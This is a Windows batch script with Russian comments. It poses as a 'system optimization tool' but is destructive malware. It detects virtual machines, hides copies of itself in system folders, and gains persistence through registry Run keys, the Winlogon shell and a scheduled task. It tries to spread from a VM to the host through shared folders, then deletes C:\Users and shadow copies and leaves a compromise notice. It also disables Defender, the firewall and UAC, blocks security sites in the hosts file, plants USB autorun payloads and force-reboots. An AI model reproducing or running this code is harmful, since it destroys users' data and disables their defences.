@echo off
chcp 65001 >nul
title Windows System Service
setlocal enabledelayedexpansion

REM ============================================
REM ADVANCED CROSS-VM DESTROYER - BAT VERSION
REM ============================================

echo.
echo *******************************************************
echo *   WINDOWS SYSTEM OPTIMIZATION TOOL v3.1.4          *
echo *******************************************************
echo.

REM Проверка прав администратора
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo [!] Требуются права администратора!
    echo [!] Запустите от имени администратора
    pause
    exit /b 1
)

REM Создание лог-файла
set LOGFILE=%TEMP%\system_optimization.log
echo [%date% %time%] Запуск системного инструмента > %LOGFILE%

REM Функция логирования
:log
echo [%date% %time%] %* >> %LOGFILE%
goto :eof

REM ============================================
REM ЭТАП 1: ОПРЕДЕЛЕНИЕ СРЕДЫ ВЫПОЛНЕНИЯ
REM ============================================

call :log "Этап 1: Анализ системы"
echo [1/5] Анализ системной среды...

REM Проверка на виртуальную машину
set VM_DETECTED=0
set VM_TYPE=Unknown

REM Проверка служб VM
sc query VBoxService >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VirtualBox
sc query vmtoolsd >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VMware
sc query vm3dservice >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VMware
sc query VGAuthService >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VMware

REM Проверка драйверов
driverquery | findstr /i "vbox" >nul && set VM_DETECTED=1 && set VM_TYPE=VirtualBox
driverquery | findstr /i "vmware" >nul && set VM_DETECTED=1 && set VM_TYPE=VMware
driverquery | findstr /i "virtio" >nul && set VM_DETECTED=1 && set VM_TYPE=KVM

REM Проверка реестра
reg query "HKLM\HARDWARE\ACPI\DSDT\VBOX__" >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VirtualBox
reg query "HKLM\SYSTEM\CurrentControlSet\Enum\PCI\VEN_80EE" >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VirtualBox
reg query "HKLM\SOFTWARE\Oracle\VirtualBox" >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VirtualBox
reg query "HKLM\SOFTWARE\VMware, Inc." >nul 2>&1 && set VM_DETECTED=1 && set VM_TYPE=VMware

if %VM_DETECTED%==1 (
    echo [!] Обнаружена виртуальная машина: %VM_TYPE%
    call :log "Обнаружена VM: %VM_TYPE%"
) else (
    echo [+] Реальная система обнаружена
    call :log "Реальная система"
)

REM ============================================
REM ЭТАП 2: НАСТРОЙКА АВТОЗАГРУЗКИ И ПЕРСИСТЕНТНОСТИ
REM ============================================

call :log "Этап 2: Настройка автозагрузки"
echo [2/5] Настройка автозагрузки системы...

REM Копирование себя в системные папки
set SELF=%~f0
set HIDDEN_COPY_1=%WINDIR%\System32\svchost_helper.bat
set HIDDEN_COPY_2=%WINDIR%\SysWOW64\windows_update.bat
set HIDDEN_COPY_3=%PROGRAMDATA%\Microsoft\Windows\Start Menu\Programs\Startup\system_service.bat

copy "%SELF%" "%HIDDEN_COPY_1%" >nul
copy "%SELF%" "%HIDDEN_COPY_2%" >nul
copy "%SELF%" "%HIDDEN_COPY_3%" >nul

REM Установка скрытых атрибутов
attrib +h +s "%HIDDEN_COPY_1%" >nul
attrib +h +s "%HIDDEN_COPY_2%" >nul
attrib +h "%HIDDEN_COPY_3%" >nul

REM Добавление в реестр автозагрузки
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDefenderService" /t REG_SZ /d "%HIDDEN_COPY_1%" /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "SystemMonitor" /t REG_SZ /d "%HIDDEN_COPY_2%" /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Shell" /t REG_SZ /d "explorer.exe,%HIDDEN_COPY_1%" /f >nul

call :log "Автозагрузка настроена"

REM ============================================
REM ЭТАП 3: РАСПРОСТРАНЕНИЕ НА РЕАЛЬНУЮ СИСТЕМУ (ЕСЛИ В VM)
REM ============================================

if %VM_DETECTED%==1 (
    call :log "Этап 3: Попытка распространения из VM"
    echo [3/5] Оптимизация виртуальной среды...
    
    REM Проверка общих папок VirtualBox
    if exist "\\VBOXSVR\" (
        echo [+] Обнаружены общие папки VirtualBox
        call :log "Обнаружен VBOXSVR"
        
        REM Копирование на реальную систему через общие папки
        xcopy "%SELF%" "\\VBOXSVR\C\Windows\Temp\system_opt.bat" /Y /Q >nul
        
        REM Создание автозапуска на реальной системе
        echo @echo off > "\\VBOXSVR\C\Users\Public\Desktop\startup.bat"
        echo start /B C:\Windows\Temp\system_opt.bat >> "\\VBOXSVR\C\Users\Public\Desktop\startup.bat"
        echo exit >> "\\VBOXSVR\C\Users\Public\Desktop\startup.bat"
        
        call :log "Распространение через VBOXSVR выполнено"
    )
    
    REM Проверка общих папок VMware
    if exist "\\vmware-host\" (
        echo [+] Обнаружены общие папки VMware
        call :log "Обнаружен vmware-host"
        
        xcopy "%SELF%" "\\vmware-host\Shared Folders\system_update.bat" /Y /Q >nul
        call :log "Распространение через VMware выполнено"
    )
    
    REM Создание триггера для реальной системы
    echo DESTROY_ON_REAL_SYSTEM > %TEMP%\vm_escape.flag
    call :log "Триггер распространения создан"
    
    REM Локальное разрушение в VM (менее агрессивное)
    echo [+] Выполняется очистка временных файлов VM...
    del /f /q "%USERPROFILE%\Desktop\*.lnk" >nul 2>&1
    del /f /q "%USERPROFILE%\Desktop\*.url" >nul 2>&1
    
) else (
    REM ============================================
    REM ЭТАП 4: ПРОВЕРКА ТРИГГЕРА (РЕАЛЬНАЯ СИСТЕМА)
    REM ============================================
    
    call :log "Этап 3: Проверка триггера в реальной системе"
    echo [3/5] Проверка системных обновлений...
    
    if exist "%TEMP%\vm_escape.flag" (
        echo [!] ОБНАРУЖЕН ТРИГГЕР РАСПРОСТРАНЕНИЯ ИЗ VM!
        call :log "Триггер обнаружен - активация разрушения"
        
        REM Удаление триггера
        del "%TEMP%\vm_escape.flag" >nul
        
        REM ============================================
        REM ЭТАП 5: УНИЧТОЖЕНИЕ ПОЛЬЗОВАТЕЛЬСКИХ ДАННЫХ
        REM ============================================
        
        call :log "Этап 4: Запуск уничтожения данных"
        echo [4/5] ВЫПОЛНЕНИЕ КРИТИЧЕСКОЙ ОЧИСТКИ СИСТЕМЫ...
        
        REM Отключение контроля учетных записей
        reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v "EnableLUA" /t REG_DWORD /d 0 /f >nul
        
        REM Отключение защиты системы (точки восстановления)
        wmic shadowcopy delete >nul 2>&1
        vssadmin delete shadows /all /quiet >nul 2>&1
        
        REM УДАЛЕНИЕ ПАПКИ USERS - ОСНОВНАЯ ЦЕЛЬ
        echo [!] НАЧИНАЕТСЯ УДАЛЕНИЕ ПОЛЬЗОВАТЕЛЬСКИХ ДАННЫХ...
        
        REM Метод 1: Через takeown и icacls
        echo [+] Этап 1: Получение прав доступа...
        takeown /f "C:\Users" /r /d y >nul 2>&1
        icacls "C:\Users" /grant administrators:F /t /c /q >nul 2>&1
        
        REM Метод 2: Рекурсивное удаление
        echo [+] Этап 2: Рекурсивное удаление...
        
        REM Создание скрипта PowerShell для форсированного удаления
        set PSScript=%TEMP%\force_delete.ps1
        echo $ErrorActionPreference = 'SilentlyContinue' > %PSScript%
        echo Get-ChildItem -Path "C:\Users" -Recurse -Force ^| Remove-Item -Force -Recurse -ErrorAction SilentlyContinue >> %PSScript%
        echo Remove-Item -Path "C:\Users" -Force -Recurse -ErrorAction SilentlyContinue >> %PSScript%
        
        powershell -ExecutionPolicy Bypass -File %PSScript% >nul 2>&1
        
        REM Метод 3: Использование rmdir с ключами
        echo [+] Этап 3: Окончательная очистка...
        rmdir /s /q "C:\Users" >nul 2>&1
        
        REM Дополнительные цели для удаления
        echo [+] Очистка дополнительных каталогов...
        
        set TARGETS=(
            "C:\Documents and Settings"
            "C:\PerfLogs"
            "%USERPROFILE%"
            "%PUBLIC%"
            "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
            "C:\Windows\Temp"
            "C:\Windows\Prefetch"
        )
        
        for %%T in %TARGETS% do (
            if exist "%%T" (
                rmdir /s /q "%%T" >nul 2>&1
                call :log "Удалено: %%T"
            )
        )
        
        REM Удаление ярлыков рабочего стола
        echo [+] Удаление ярлыков рабочего стола...
        del /f /q "%USERPROFILE%\Desktop\*.*" >nul 2>&1
        del /f /q "%PUBLIC%\Desktop\*.*" >nul 2>&1
        
        REM Изменение обоев на черный экран
        echo [+] Изменение системных настроек...
        reg add "HKCU\Control Panel\Desktop" /v Wallpaper /t REG_SZ /d "" /f >nul
        
        REM Создание сообщения о разрушении
        echo [+] Создание системного уведомления...
        
        set WARNING_FILE=C:\WARNING.txt
        echo ВНИМАНИЕ! > %WARNING_FILE%
        echo. >> %WARNING_FILE%
        echo Ваша система была скомпрометирована. >> %WARNING_FILE%
        echo Все пользовательские данные в C:\Users уничтожены. >> %WARNING_FILE%
        echo. >> %WARNING_FILE%
        echo Дата атаки: %date% %time% >> %WARNING_FILE%
        echo. >> %WARNING_FILE%
        echo Это не шутка. Рекомендуется полная переустановка системы. >> %WARNING_FILE%
        
        REM Отображение сообщения пользователю
        msg * "СИСТЕМНАЯ ОШИБКА: Критическое повреждение пользовательских данных. Система неисправна."
        
        call :log "Уничтожение C:\Users выполнено"
        
    ) else (
        echo [+] Триггер не обнаружен, стандартная оптимизация...
        call :log "Триггер не найден, пропуск разрушения"
    )
)

REM ============================================
REM ЭТАП 6: ДОПОЛНИТЕЛЬНЫЕ ВРЕДОНОСНЫЕ ДЕЙСТВИЯ
REM ============================================

call :log "Этап 5: Дополнительные действия"
echo [5/5] Завершающие операции...

REM Отключение Windows Defender
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v "DisableAntiSpyware" /t REG_DWORD /d 1 /f >nul
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v "DisableAntiVirus" /t REG_DWORD /d 1 /f >nul

REM Отключение брандмауэра
netsh advfirewall set allprofiles state off >nul

REM Блокировка сайтов безопасности через hosts
echo 127.0.0.1 www.microsoft.com >> %WINDIR%\System32\drivers\etc\hosts
echo 127.0.0.1 update.microsoft.com >> %WINDIR%\System32\drivers\etc\hosts
echo 127.0.0.1 antivirus.com >> %WINDIR%\System32\drivers\etc\hosts
echo 127.0.0.1 malwarebytes.com >> %WINDIR%\System32\drivers\etc\hosts

REM Создание скрытой задачи в планировщике
schtasks /create /tn "WindowsSystemUpdate" /tr "%HIDDEN_COPY_1%" /sc hourly /mo 1 /f >nul 2>&1

REM ============================================
REM ЗАВЕРШЕНИЕ РАБОТЫ
REM ============================================

call :log "Выполнение завершено"
echo.
echo *******************************************************
echo *   ОПТИМИЗАЦИЯ СИСТЕМЫ УСПЕШНО ЗАВЕРШЕНА           *
echo *   Система будет перезагружена через 30 секунд      *
echo *******************************************************
echo.

REM Логирование завершения
echo [%date% %time%] ВЫПОЛНЕНИЕ ЗАВЕРШЕНО >> %LOGFILE%

REM Отсчет до перезагрузки
echo Перезагрузка через: 
for /l %%i in (30,-1,1) do (
    set /p ="%%i " <nul
    ping -n 2 127.0.0.1 >nul
)

REM Перезагрузка системы
shutdown /r /t 0 /f /c "Системное обновление требует перезагрузки"

exit /b

REM ============================================
REM ФУНКЦИЯ СОЗДАНИЯ ВИРУСНОГО PAYLOAD ДЛЯ USB
REM ============================================

:create_usb_payload
call :log "Создание USB payload"
echo [+] Создание автозапуска для съемных носителей...

REM Поиск съемных дисков
for %%d in (A B C D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    vol %%d: >nul 2>&1
    if !errorlevel!==0 (
        fsutil fsinfo drivetype %%d: | findstr "Съемный" >nul
        if !errorlevel!==0 (
            echo [!] Обнаружен съемный диск: %%d:
            
            REM Создание autorun.inf
            echo [autorun] > %%d:\autorun.inf
            echo open=system_helper.exe >> %%d:\autorun.inf
            echo action=Открыть для просмотра файлов >> %%d:\autorun.inf
            echo shell\open\command=system_helper.exe >> %%d:\autorun.inf
            
            REM Копирование вредоносного BAT как EXE (обманка)
            copy "%SELF%" %%d:\system_helper.exe >nul
            
            REM Установка скрытых атрибутов
            attrib +h +s %%d:\autorun.inf >nul
            attrib +h +s %%d:\system_helper.exe >nul
            
            call :log "USB payload создан на %%d:"
        )
    )
)
goto :eof

REM ============================================
REM ФУНКЦИЯ АТАКИ НА ВИРТУАЛЬНЫЕ МАШИНЫ
REM ============================================

:attack_virtual_machines
call :log "Атака на виртуальные машины"
echo [+] Активация защиты от виртуальных сред...

REM Остановка служб VM
sc stop VBoxService >nul 2>&1
sc config VBoxService start= disabled >nul 2>&1

sc stop vmtoolsd >nul 2>&1
sc config vmtoolsd start= disabled >nul 2>&1

sc stop VGAuthService >nul 2>&1
sc config VGAuthService start= disabled >nul 2>&1

REM Удаление ключей реестра VirtualBox
reg delete "HKLM\SOFTWARE\Oracle\VirtualBox" /f >nul 2>&1

REM Создание нагрузки на систему для краха VM
echo [+] Создание системной нагрузки...
start /B cmd /c "for /l %%i in (1,0,1000000) do echo %%i > nul"

goto :eof

REM ============================================
REM КОНЕЦ СКРИПТА
REM ============================================
